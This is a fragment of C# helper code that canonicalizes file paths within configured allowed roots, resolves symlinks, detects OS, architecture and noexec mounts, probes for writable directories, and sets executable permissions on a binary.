        List<string> roots = SplitAllowedRoots(allowedRootsRaw);
        if (roots.Count == 0) return null;
        List<string> candidates = new List<string>();
        for (int i = 0; i < roots.Count; i++)
        {
            string canon = CanonicalizePath(roots[i]);
            if (canon != null) candidates.Add(canon);
        }
        for (int i = 0; i < candidates.Count; i++)
        {
            if (Directory.Exists(candidates[i]) && ProbeWritable(candidates[i])) return candidates[i];
        }
        if (candidates.Count > 0) return candidates[0];
        return null;
    }

    private static string ExtractAllowedRoots(Dictionary<string, object> args)
    {
        if (args == null) return "";
        object v;
        if (!args.TryGetValue("allowed_roots", out v) || v == null) return "";
        List<object> list = v as List<object>;
        if (list != null)
        {
            StringBuilder sb = new StringBuilder();
            for (int i = 0; i < list.Count; i++)
            {
                object item = list[i];
                if (item == null) continue;
                if (sb.Length > 0) sb.Append('\n');
                sb.Append(item is byte[] ? Encoding.UTF8.GetString((byte[])item) : Convert.ToString(item, CultureInfo.InvariantCulture));
            }
            return sb.ToString();
        }
        if (v is byte[]) return Encoding.UTF8.GetString((byte[])v);
        return Convert.ToString(v, CultureInfo.InvariantCulture) ?? "";
    }

    private static List<string> SplitAllowedRoots(string allowedRootsRaw)
    {
        List<string> roots = new List<string>();
        if (string.IsNullOrEmpty(allowedRootsRaw)) return roots;
        string[] lines = allowedRootsRaw.Split(new char[] { '\r', '\n' }, StringSplitOptions.RemoveEmptyEntries);
        for (int i = 0; i < lines.Length; i++)
        {
            string t = lines[i].Trim();
            if (t.Length > 0) roots.Add(t);
        }
        return roots;
    }

    private static bool HasAllowedRoots(string allowedRootsRaw)
    {
        return SplitAllowedRoots(allowedRootsRaw).Count > 0;
    }

    private static bool HasControlChar(string s)
    {
        if (s == null) return false;
        for (int i = 0; i < s.Length; i++)
        {
            char c = s[i];
            if (c <= 0x1F || c == 0x7F) return true;
        }
        return false;
    }

    private static bool IsExplicitAbsolutePath(string p)
    {
        if (string.IsNullOrEmpty(p)) return false;
        string s = p.Trim();
        if (s.Length == 0) return false;
        if (s.StartsWith("/", StringComparison.Ordinal) || s.StartsWith("\\\\", StringComparison.Ordinal)) return true;
        if (s.Length >= 3 && char.IsLetter(s[0]) && s[1] == ':' && (s[2] == '\\' || s[2] == '/')) return true;
        return false;
    }

    private static string CanonicalizePath(string rawPath)
    {
        if (string.IsNullOrEmpty(rawPath)) return null;
        string trimmed = rawPath.Trim();
        if (trimmed.Length == 0 || HasControlChar(trimmed)) return null;

        string full;
        try { full = Path.GetFullPath(trimmed); }
        catch { return null; }

        string direct = TryCanonicalizeExisting(full);
        if (direct != null) return TrimTrailingPathSep(direct);
        if (IsDanglingReparseOrSymlink(full)) return null;

        List<string> tail = new List<string>();
        string cur = full;
        while (true)
        {
            string name = Path.GetFileName(cur);
            string parent = Path.GetDirectoryName(cur);
            if (string.IsNullOrEmpty(parent) || parent == cur)
            {
                return TrimTrailingPathSep(full);
            }
            if (!string.IsNullOrEmpty(name)) tail.Insert(0, name);
            cur = parent;
            string ancReal = TryCanonicalizeExisting(cur);
            if (ancReal != null)
            {
                string rebuilt = ancReal;
                for (int i = 0; i < tail.Count; i++) rebuilt = Path.Combine(rebuilt, tail[i]);
                try { return TrimTrailingPathSep(Path.GetFullPath(rebuilt)); }
                catch { return null; }
            }
            if (IsDanglingReparseOrSymlink(cur)) return null;
        }
    }

    private static string TryCanonicalizeExisting(string fullPath)
    {
        if (!File.Exists(fullPath) && !Directory.Exists(fullPath)) return null;
#if NET8_MODERN
        return ResolveModernPathWithAncestors(fullPath);
#else
        if (Path.DirectorySeparatorChar == '\\') return TryWin32FinalPath(fullPath);
        return TryPosixRealPath(fullPath);
#endif
    }

#if NET8_MODERN
    private static string ResolveModernPathWithAncestors(string fullPath)
    {
        try
        {
            string root = Path.GetPathRoot(fullPath);
            if (string.IsNullOrEmpty(root)) return null;
            string rel = fullPath.Substring(root.Length);
            string[] segs = rel.Split(new char[] { Path.DirectorySeparatorChar, Path.AltDirectorySeparatorChar }, StringSplitOptions.RemoveEmptyEntries);
            string cur = root;
            cur = ResolveSingleModernTarget(cur) ?? cur;
            for (int i = 0; i < segs.Length; i++)
            {
                string next = Path.Combine(cur, segs[i]);
                if (!File.Exists(next) && !Directory.Exists(next)) return null;
                cur = ResolveSingleModernTarget(next) ?? next;
            }
            return Path.GetFullPath(cur);
        }
        catch
        {
            return null;
        }
    }

    private static string ResolveSingleModernTarget(string path)
    {
        try
        {
            FileSystemInfo info = Directory.Exists(path) ? (FileSystemInfo)new DirectoryInfo(path) : new FileInfo(path);
            FileSystemInfo resolved = info.ResolveLinkTarget(true);
            return resolved != null ? Path.GetFullPath(resolved.FullName) : null;
        }
        catch
        {
            return null;
        }
    }
#else
    private static string TryWin32FinalPath(string path)
    {
        IntPtr handle = CreateFileW(path, 0u, FileShareAll, IntPtr.Zero, OpenExisting, FileFlagBackupSemantics, IntPtr.Zero);
        if (handle == IntPtr.Zero || handle == new IntPtr(-1)) return null;
        try
        {
            StringBuilder sb = new StringBuilder(1024);
            uint n = GetFinalPathNameByHandleW(handle, sb, (uint)sb.Capacity, 0u);
            if (n == 0u) return null;
            if (n >= sb.Capacity)
            {
                sb = new StringBuilder((int)n + 1);
                n = GetFinalPathNameByHandleW(handle, sb, (uint)sb.Capacity, 0u);
                if (n == 0u) return null;
            }
            string finalPath = sb.ToString();
            if (finalPath.StartsWith("\\\\?\\UNC\\", StringComparison.OrdinalIgnoreCase))
            {
                return "\\\\" + finalPath.Substring(8);
            }
            if (finalPath.StartsWith("\\\\?\\", StringComparison.OrdinalIgnoreCase))
            {
                return finalPath.Substring(4);
            }
            return finalPath;
        }
        finally
        {
            CloseHandle(handle);
        }
    }

    private static string TryPosixRealPath(string path)
    {
        IntPtr buf = Marshal.AllocHGlobal(8192);
        try
        {
            IntPtr res = PosixRealPath(path, buf);
            if (res == IntPtr.Zero) return null;
            return Marshal.PtrToStringAnsi(res);
        }
        finally
        {
            Marshal.FreeHGlobal(buf);
        }
    }
#endif

    private static bool IsDanglingReparseOrSymlink(string path)
    {
        try
        {
#if NET8_MODERN
            FileSystemInfo info = Directory.Exists(path) ? (FileSystemInfo)new DirectoryInfo(path) : new FileInfo(path);
            if (!string.IsNullOrEmpty(info.LinkTarget))
            {
                return !File.Exists(path) && !Directory.Exists(path);
            }
            return false;
#else
            if (Path.DirectorySeparatorChar == '\\')
            {
                uint attrs = GetFileAttributesW(path);
                if (attrs != InvalidFileAttributes && (attrs & FileAttributeReparsePoint) != 0)
                {
                    return TryWin32FinalPath(path) == null;
                }
                return false;
            }
            IntPtr buf = Marshal.AllocHGlobal(4096);
            try
            {
                long n = PosixReadLink(path, buf, new IntPtr(4096)).ToInt64();
                return n >= 0 && TryPosixRealPath(path) == null;
            }
            finally
            {
                Marshal.FreeHGlobal(buf);
            }
#endif
        }
        catch
        {
            return false;
        }
    }

    private static string TrimTrailingPathSep(string p)
    {
        if (string.IsNullOrEmpty(p)) return p;
        while (p.Length > 1 && (p.EndsWith("/", StringComparison.Ordinal) || p.EndsWith("\\", StringComparison.Ordinal)))
        {
            if (p.Length == 3 && char.IsLetter(p[0]) && p[1] == ':') break;
            if (p.Length == 2 && p[0] == '\\' && p[1] == '\\') break;
            p = p.Substring(0, p.Length - 1);
        }
        return p;
    }

    private static bool PathWithinRoot(string canonTarget, string canonRoot)
    {
        if (string.IsNullOrEmpty(canonTarget) || string.IsNullOrEmpty(canonRoot)) return false;
        string t = TrimTrailingPathSep(canonTarget);
        string r = TrimTrailingPathSep(canonRoot);
        StringComparison cmp = Path.DirectorySeparatorChar == '\\' ? StringComparison.OrdinalIgnoreCase : StringComparison.Ordinal;
        if (string.Equals(t, r, cmp)) return true;
        string prefix = (r.EndsWith("/", StringComparison.Ordinal) || r.EndsWith("\\", StringComparison.Ordinal))
            ? r : (r + Path.DirectorySeparatorChar);
        return t.StartsWith(prefix, cmp);
    }

    private static string CanonicalizeWithinAllowedRoots(string rawPath, string allowedRootsRaw)
    {
        if (string.IsNullOrEmpty(rawPath)) return null;
        if (HasAllowedRoots(allowedRootsRaw) && !IsExplicitAbsolutePath(rawPath)) return null;
        string canonTarget = CanonicalizePath(rawPath);
        if (canonTarget == null) return null;
        List<string> roots = SplitAllowedRoots(allowedRootsRaw);
        if (roots.Count == 0) return canonTarget;
        for (int i = 0; i < roots.Count; i++)
        {
            string canonRoot = CanonicalizePath(roots[i]);
            if (canonRoot != null && PathWithinRoot(canonTarget, canonRoot)) return canonTarget;
        }
        return null;
    }

    // ==================== Platform & Mount Utilities ====================

    private static string DetectOsDescription()
    {
#if NET8_MODERN
        string desc = RuntimeInformation.OSDescription;
        if (RuntimeInformation.IsOSPlatform(OSPlatform.Windows)) return desc;
        if (RuntimeInformation.IsOSPlatform(OSPlatform.OSX)) return "Darwin " + desc;
        if (RuntimeInformation.IsOSPlatform(OSPlatform.Linux)) return "Linux " + desc;
        return desc;
#else
        string v = Environment.OSVersion.Version.ToString();
        if (Path.DirectorySeparatorChar == '\\') return "Windows " + v;
        try
        {
            if (File.Exists("/proc/sys/kernel/ostype") && File.ReadAllText("/proc/sys/kernel/ostype").IndexOf("Linux", StringComparison.OrdinalIgnoreCase) >= 0)
                return "Linux " + v;
        }
        catch { }
        try
        {
            if (File.Exists("/System/Library/CoreServices/SystemVersion.plist")) return "Darwin " + v;
        }
        catch { }
        return Environment.OSVersion.ToString();
#endif
    }

    private static string DetectProcessArch()
    {
#if NET8_MODERN
        Architecture pa = RuntimeInformation.ProcessArchitecture;
        if (pa == Architecture.X64) return "amd64";
        if (pa == Architecture.X86) return "x86";
        if (pa == Architecture.Arm64) return "arm64";
        return pa.ToString().ToLowerInvariant();
#else
        try
        {
            Type ri = Type.GetType("System.Runtime.InteropServices.RuntimeInformation")
                ?? Type.GetType("System.Runtime.InteropServices.RuntimeInformation, System.Runtime.InteropServices.RuntimeInformation");
            if (ri != null)
            {
                PropertyInfo p = ri.GetProperty("ProcessArchitecture");
                if (p != null)
                {
                    string a = Convert.ToString(p.GetValue(null, null), CultureInfo.InvariantCulture);
                    if (a == "X64") return "amd64";
                    if (a == "X86") return "x86";
                    if (a == "Arm64") return "arm64";
                    if (!string.IsNullOrEmpty(a)) return a.ToLowerInvariant();
                }
            }
        }
        catch { }
        return IntPtr.Size == 8 ? "amd64" : "x86";
#endif
    }

    private static string NormalizeOs(string raw)
    {
        string s = (raw ?? "").Trim().ToLowerInvariant();
        if (s.IndexOf("mac", StringComparison.Ordinal) >= 0 || s.IndexOf("darwin", StringComparison.Ordinal) >= 0 || s.IndexOf("os x", StringComparison.Ordinal) >= 0) return "darwin";
        if (s.IndexOf("win", StringComparison.Ordinal) >= 0) return "windows";
        if (s.IndexOf("linux", StringComparison.Ordinal) >= 0) return "linux";
        return s;
    }

    private static string NormalizeArch(string raw)
    {
        string s = (raw ?? "").Trim().ToLowerInvariant();
        if (s == "amd64" || s == "x86_64" || s == "x64") return "x86_64";
        if (s == "aarch64" || s == "arm64") return "aarch64";
        if (s == "386" || s == "x86" || s == "i386" || s == "i486" || s == "i586" || s == "i686") return "x86";
        return s;
    }

    private static string DetectBits(string normArch)
    {
        if (normArch == "x86") return "32";
        if (normArch == "x86_64" || normArch == "aarch64") return "64";
        return IntPtr.Size == 8 ? "64" : "32";
    }

    private static bool SetExecutableMode(string binPath)
    {
#if NET8_MODERN
        if (!OperatingSystem.IsWindows())
        {
            try
            {
                File.SetUnixFileMode(binPath,
                    UnixFileMode.UserRead | UnixFileMode.UserWrite | UnixFileMode.UserExecute);
                return true;
            }
            catch { }
        }
#endif
        try
        {
            return PosixChmod(binPath, 448) == 0;
        }
        catch
        {
            return false;
        }
    }

    private static bool ProbeWritable(string dirPath)
    {
        if (string.IsNullOrEmpty(dirPath) || !Directory.Exists(dirPath)) return false;
        string tmp = Path.Combine(dirPath, ".hlp-tmp-" + RandomHex(4) + ".tmp");
        try
        {
            using (FileStream fs = new FileStream(tmp, FileMode.CreateNew, FileAccess.Write, FileShare.None))
            {
                fs.WriteByte(1);
            }
            return true;
        }
        catch
        {
            return false;
        }
        finally
        {
            try { if (File.Exists(tmp)) File.Delete(tmp); } catch { }
        }
    }

    private static bool IsLinuxNoExec(string dirPath)
    {
        if (string.IsNullOrEmpty(dirPath)) return false;
        if (NormalizeOs(DetectOsDescription()) != "linux") return false;
        string target = CanonicalizePath(dirPath) ?? Path.GetFullPath(dirPath);
        string mountFile = "/proc/self/mountinfo";
        bool mi = true;
        if (!File.Exists(mountFile))
        {
            mountFile = "/proc/mounts";
            mi = false;
        }
        if (!File.Exists(mountFile)) return false;

        int bestLen = -1;
        bool bestNoExec = false;
        try
        {
            using (StreamReader sr = new StreamReader(mountFile, Encoding.UTF8))
            {
                string line;
                while ((line = sr.ReadLine()) != null)
                {
                    string mp = null;
                    string opts = null;
                    if (mi)
                    {
                        string[] parts = line.Split(' ');
                        if (parts.Length >= 6)
                        {
                            mp = UnescapeMountPath(parts[4]);
                            opts = parts[5];
                            int sep = line.IndexOf(" - ", StringComparison.Ordinal);
                            if (sep > 0)
                            {
                                string[] after = line.Substring(sep + 3).Split(' ');
                                if (after.Length >= 3) opts = opts + "," + after[2];
                            }
                        }
                    }
                    else
                    {
                        string[] parts = line.Split(' ');
                        if (parts.Length >= 4)
                        {
                            mp = UnescapeMountPath(parts[1]);
                            opts = parts[3];
                        }
                    }
                    if (mp == null || opts == null) continue;
                    bool match = mp == "/" ? target.StartsWith("/", StringComparison.Ordinal) : (target == mp || target.StartsWith(mp + "/", StringComparison.Ordinal));
                    if (match && mp.Length > bestLen)
                    {
                        bestLen = mp.Length;
                        bestNoExec = HasNoExecOption(opts);
                    }
                }
            }
        }
        catch { }
        return bestNoExec;
    }

    private static bool HasNoExecOption(string opts)
    {
        if (string.IsNullOrEmpty(opts)) return false;
        string[] tokens = opts.Split(',');
        for (int i = 0; i < tokens.Length; i++)
        {
            if (tokens[i].Trim() == "noexec") return true;
        }
        return false;
    }

    private static string UnescapeMountPath(string raw)
    {
        if (string.IsNullOrEmpty(raw) || raw.IndexOf('\\') < 0) return raw ?? "";
        StringBuilder sb = new StringBuilder(raw.Length);
        for (int i = 0; i < raw.Length; i++)
        {
            char c = raw[i];
            if (c == '\\' && i + 3 < raw.Length)
            {
                try
                {
                    int val = Convert.ToInt32(raw.Substring(i + 1, 3), 8);
                    sb.Append((char)val);
                    i += 3;
                    continue;
                }
                catch { }
            }
            sb.Append(c);
        }
        return sb.ToString();
    }

    private static void DeleteDirectoryRecursive(string path)
    {
        if (string.IsNullOrEmpty(path) || !Directory.Exists(path)) return;
        try { Directory.Delete(path, true); } catch { }
    }

    private static void WriteBE16(byte[] b, int off, int v)
    {
        b[off] = (byte)((v >> 8) & 0xFF);
        b[off + 1] = (byte)(v & 0xFF);
    }

    private static void WriteBE32(byte[] b, int off, int v)
    {
        b[off] = (byte)((v >> 24) & 0xFF);
        b[off + 1] = (byte)((v >> 16) & 0xFF);
        b[off + 2] = (byte)((v >> 8) & 0xFF);
        b[off + 3] = (byte)(v & 0xFF);
    }

    private static string Sha256Hex(byte[] data)
    {
        using (SHA256 sha = SHA256.Create())
        {
            return HexEncode(sha.ComputeHash(data));
        }
    }

    private static string RandomHex(int byteLen)
    {
        byte[] b = new byte[byteLen];
        RandomNumberGenerator rng = RandomNumberGenerator.Create();
        try
        {
            rng.GetBytes(b);
        }
        finally
        {
            IDisposable disp = rng as IDisposable;
            if (disp != null) disp.Dispose();
        }
        return HexEncode(b);
    }

    private static string HexEncode(byte[] b)
    {
        StringBuilder sb = new StringBuilder(b.Length * 2);
        for (int i = 0; i < b.Length; i++) sb.Append(b[i].ToString("x2", CultureInfo.InvariantCulture));
        return sb.ToString();
    }

    private static string SanitizeToken(string raw)
    {
        if (string.IsNullOrEmpty(raw)) return "host";
        StringBuilder sb = new StringBuilder(raw.Length);
        for (int i = 0; i < raw.Length && sb.Length < 24; i++)
        {
            char c = raw[i];
            if (char.IsLetterOrDigit(c) || c == '-' || c == '_') sb.Append(c);
        }
        return sb.Length > 0 ? sb.ToString() : "host";
    }

    private static int ParseTimeoutMs(string raw)
    {
        int v = ParseInt(raw, DefaultTimeoutMs);
        if (v < 100) v = DefaultTimeoutMs;
        if (v > MaxTimeoutMs) v = MaxTimeoutMs;
        return v;
    }

    private static bool IsTrue(string s)
    {
        return s == "1" || string.Equals(s, "true", StringComparison.OrdinalIgnoreCase);
    }

    private static int ParseInt(string s, int def)
    {
        int v;
        return int.TryParse((s ?? "").Trim(), NumberStyles.Integer, CultureInfo.InvariantCulture, out v) ? v : def;
    }

    private static string ArgString(Dictionary<string, object> args, string key, string def)
    {
        if (args == null) return def;
        object v;
        if (!args.TryGetValue(key, out v) || v == null) return def;
        if (v is byte[]) return Encoding.UTF8.GetString((byte[])v);
        List<object> list = v as List<object>;
        if (list != null)
        {
            StringBuilder sb = new StringBuilder();
            for (int i = 0; i < list.Count; i++)
            {
                if (i > 0) sb.Append('\n');
                object item = list[i];
                if (item != null) sb.Append(item is byte[] ? Encoding.UTF8.GetString((byte[])item) : Convert.ToString(item, CultureInfo.InvariantCulture));
            }
            return sb.ToString();
        }
        return Convert.ToString(v, CultureInfo.InvariantCulture) ?? def;
    }

    private static byte[] ArgBytes(Dictionary<string, object> args, string key)
    {
        if (args == null) return null;
        object v;
        if (!args.TryGetValue(key, out v) || v == null) return null;
        if (v is byte[]) return (byte[])v;
        if (v is string) return Encoding.UTF8.GetBytes((string)v);
        return null;
    }

    private static void SetErr(Dictionary<string, object> output, string code, string msg)
    {
        output["ok"] = "0";
        output["error_code"] = code;
        output["error_message"] = string.IsNullOrEmpty(msg) ? code : msg;
    }
}
